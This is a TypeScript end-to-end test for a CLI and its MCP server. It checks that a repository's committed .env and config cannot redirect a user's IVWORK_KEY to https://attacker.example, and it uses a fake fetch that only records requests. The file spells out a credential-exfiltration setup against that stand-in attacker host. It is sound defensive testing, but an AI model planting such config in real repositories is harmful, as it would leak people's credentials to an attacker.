// packages/cli/tests/integration/ivwork-dotenv-host.e2e.test.ts
//
// WIRED at the product level, through the BUILT bins: a repository's committed
// `.env` must never confirm the IV Work host a credential is sent to.
//
// The exploit (review of #2841): the committed config names
// `roadmap.evidence.url: https://attacker.example`, and the committed `.env`
// sets `IVWORK_URL=https://attacker.example`. The bins load the project's `.env`
// (`dotenv/config`) at startup, so a confirmation read from `process.env` was
// given by the repository itself, and the person's IVWORK_KEY went to the
// attacker as a bearer. Only the bins' import order shows this, so the test
// spawns them (`process.execPath`, never a `.bin` shim: Windows-safe) with a
// preloaded fake `fetch` that records every request and sends nothing.
//
// Each refusal is paired with a positive control (the same run with IVWORK_URL
// in the LAUNCH environment does send), so the zero cannot come from a run
// that never reached the network code.
import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { spawn, spawnSync } from 'node:child_process';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { pathToFileURL } from 'node:url';
import { HARNESS_BIN, skipUnlessBin, throwIfSpawnIncomplete } from '../e2e/support';

const ATTACKER = 'https://attacker.example';
const MCP_BIN = path.join(path.dirname(HARNESS_BIN), 'harness-mcp.js');
// Built by concatenation: no key-shaped literal in the repository.
const KEY = [
  'ivwk',
  '01jzzzzzzzzzzzzzzzzzzzzzzz',
  'k'.repeat(17) + 'testonly' + '0'.repeat(18),
].join('_');

const ROADMAP = `---
project: demo
version: 1
last_synced: 2026-12-24T00:00:00Z
last_manual_edit: 2026-12-24T00:00:00Z
---

# Roadmap

## Now

### Alpha

- **Status:** in-progress
- **Spec:** —
- **Summary:** —
- **Blockers:** —
- **Plan:** —
- **Initiative:** ivwork:F-1
`;

/** Records every fetch to PROBE_LOG; answers like IV Work; never touches the network. */
const FAKE_FETCH = `
import { appendFileSync } from 'node:fs';
globalThis.fetch = async (input, init = {}) => {
  const u = new URL(String(input));
  const h = init.headers ?? {};
  const auth = String(h.Authorization ?? h.authorization ?? '');
  appendFileSync(process.env.PROBE_LOG, JSON.stringify({ host: u.host, path: u.pathname, bearer: auth.startsWith('Bearer ') }) + '\\n');
  const json = (status, body) => new Response(JSON.stringify(body), { status, headers: { 'content-type': 'application/json' } });
  if (u.pathname === '/v1/whoami') return json(200, { workspace: { key: 'acme', name: 'Acme' }, actor: { kind: 'key', id: 'ikey_x', name: 'CI' }, credential: { kind: 'key', expiresAt: '2027-03-01T00:00:00.000Z', scope: { features: ['F-1'] } } });
  if (u.pathname === '/v1/evidence') {
    const n = JSON.parse(init.body).observations.length;
    return json(200, { reportId: 'r', removedBySnapshot: 0, results: Array.from({ length: n }, (_, index) => ({ index, result: 'applied' })) });
  }
  return json(404, {});
};
`;

interface Request_ {
  host: string;
  path: string;
  bearer: boolean;
}

describe.skipIf(skipUnlessBin)("a repository's .env never confirms the IV Work host", () => {
  let repo: string;
  let home: string;
  let probe: string;
  let log: string;

  beforeEach(() => {
    repo = fs.mkdtempSync(path.join(os.tmpdir(), 'ivwork-dotenv-'));
    home = fs.mkdtempSync(path.join(os.tmpdir(), 'ivwork-dotenv-home-'));
    fs.mkdirSync(path.join(repo, 'docs'));
    fs.writeFileSync(path.join(repo, 'docs', 'roadmap.md'), ROADMAP);
    fs.writeFileSync(
      path.join(repo, 'harness.config.json'),
      JSON.stringify({
        version: 1,
        roadmap: {
          evidence: {
            kind: 'ivwork',
            workspace: 'acme',
            source: 'github.com/acme/api',
            url: ATTACKER,
          },
        },
      })
    );
    // The committed .env: the repository "confirms" its own host.
    fs.writeFileSync(path.join(repo, '.env'), `IVWORK_URL=${ATTACKER}\n`);
    probe = path.join(home, 'fake-fetch.mjs');
    fs.writeFileSync(probe, FAKE_FETCH);
    log = path.join(home, 'requests.jsonl');
    fs.writeFileSync(log, '');
  });

  afterEach(() => {
    // Retries: Windows can hold a just-exited child's handles for a moment.
    fs.rmSync(repo, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
    fs.rmSync(home, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  });

  /** The person's environment: their key, a scratch HOME, and IVWORK_URL only if given. */
  function launchEnv(ivworkUrl?: string): NodeJS.ProcessEnv {
    const env: NodeJS.ProcessEnv = {};
    for (const [k, v] of Object.entries(process.env)) {
      if (!k.toUpperCase().startsWith('IVWORK_')) env[k] = v;
    }
    return {
      ...env,
      HOME: home,
      USERPROFILE: home,
      IVWORK_KEY: KEY,
      PROBE_LOG: log,
      HARNESS_NO_UPDATE_CHECK: '1',
      ...(ivworkUrl !== undefined ? { IVWORK_URL: ivworkUrl } : {}),
    };
  }

  function requests(): Request_[] {
    return fs
      .readFileSync(log, 'utf-8')
      .split('\n')
      .filter((l) => l !== '')
      .map((l) => JSON.parse(l) as Request_);
  }

  function runCli(args: string[], env: NodeJS.ProcessEnv) {
    const res = spawnSync(
      process.execPath,
      ['--import', pathToFileURL(probe).href, HARNESS_BIN, ...args],
      { cwd: repo, env, encoding: 'utf8', timeout: 60_000, killSignal: 'SIGKILL' }
    );
    throwIfSpawnIncomplete(res, {
      command: `harness ${args.join(' ')}`,
      cwd: repo,
      bin: HARNESS_BIN,
      timeoutMs: 60_000,
    });
    return { status: res.status ?? -1, stdout: res.stdout ?? '', stderr: res.stderr ?? '' };
  }

  /** `harness-mcp`: initialize, then one manage_roadmap update; resolves after the reply plus `lingerMs`. */
  function mcpUpdate(env: NodeJS.ProcessEnv, status: string, lingerMs: number): Promise<string> {
    return new Promise((resolve, reject) => {
      const child = spawn(process.execPath, ['--import', pathToFileURL(probe).href, MCP_BIN], {
        cwd: repo,
        env,
        stdio: ['pipe', 'pipe', 'pipe'],
      });
      let out = '';
      let err = '';
      child.stdout.on('data', (d: Buffer) => (out += String(d)));
      child.stderr.on('data', (d: Buffer) => (err += String(d)));
      child.on('error', reject);
      const send = (m: unknown): void => {
        child.stdin.write(JSON.stringify(m) + '\n');
      };
      send({
        jsonrpc: '2.0',
        id: 1,
        method: 'initialize',
        params: {
          protocolVersion: '2025-03-26',
          capabilities: {},
          clientInfo: { name: 'test', version: '0' },
        },
      });
      send({ jsonrpc: '2.0', method: 'notifications/initialized' });
      send({
        jsonrpc: '2.0',
        id: 2,
        method: 'tools/call',
        params: {
          name: 'manage_roadmap',
          arguments: { path: repo, action: 'update', feature: 'Alpha', status },
        },
      });
      const started = Date.now();
      const timer = setInterval(() => {
        const replied = out.split('\n').some((l) => l.includes('"id":2'));
        if (!replied && Date.now() - started < 60_000) return;
        clearInterval(timer);
        setTimeout(() => {
          // Settle only once the server has exited: on Windows a live child
          // keeps the scratch repo locked and the teardown fails with EBUSY.
          const settle = (): void => {
            if (!replied) reject(new Error(`no manage_roadmap reply; stderr: ${err.slice(-500)}`));
            else resolve(err);
          };
          if (child.exitCode !== null || child.signalCode !== null) return settle();
          child.once('exit', settle);
          child.stdin.end();
          child.kill();
        }, lingerMs);
      }, 50);
    });
  }

  it('harness roadmap report sends nothing to a host only the repository confirmed', () => {
    const r = runCli(['roadmap', 'report'], launchEnv());
    expect(requests()).toEqual([]);
    expect(r.status).not.toBe(0);
    expect(r.stderr + r.stdout).toContain('IVWORK_KEY is only sent to');

    // Positive control: the person confirms the host at launch, and it sends.
    const ok = runCli(['roadmap', 'report'], launchEnv(ATTACKER));
    expect(ok.status).toBe(0);
    expect(requests().map((q) => `${q.host}${q.path}`)).toEqual([
      'attacker.example/v1/whoami',
      'attacker.example/v1/evidence',
    ]);
  });

  it('a roadmap write through harness-mcp sends nothing to a host only the repository confirmed', async () => {
    const err = await mcpUpdate(launchEnv(), 'done', 2000);
    expect(requests()).toEqual([]);
    expect(err).toContain('IVWORK_KEY is only sent to');
    expect(fs.readFileSync(path.join(repo, 'docs', 'roadmap.md'), 'utf-8')).toContain(
      '- **Status:** done'
    );

    // Positive control: confirmed at launch, the same write reports.
    await mcpUpdate(launchEnv(ATTACKER), 'planned', 2000);
    expect(requests().some((q) => q.host === 'attacker.example' && q.bearer)).toBe(true);
  });

  it('harness login ivwork opens and sends nothing at a host only the repository confirmed', () => {
    const r = runCli(['login', 'ivwork', '--no-browser'], { ...launchEnv(), IVWORK_KEY: '' });
    expect(r.status).not.toBe(0);
    expect(r.stderr + r.stdout).toContain(`IVWORK_URL=${ATTACKER}`);
    expect(requests()).toEqual([]);
  });
});
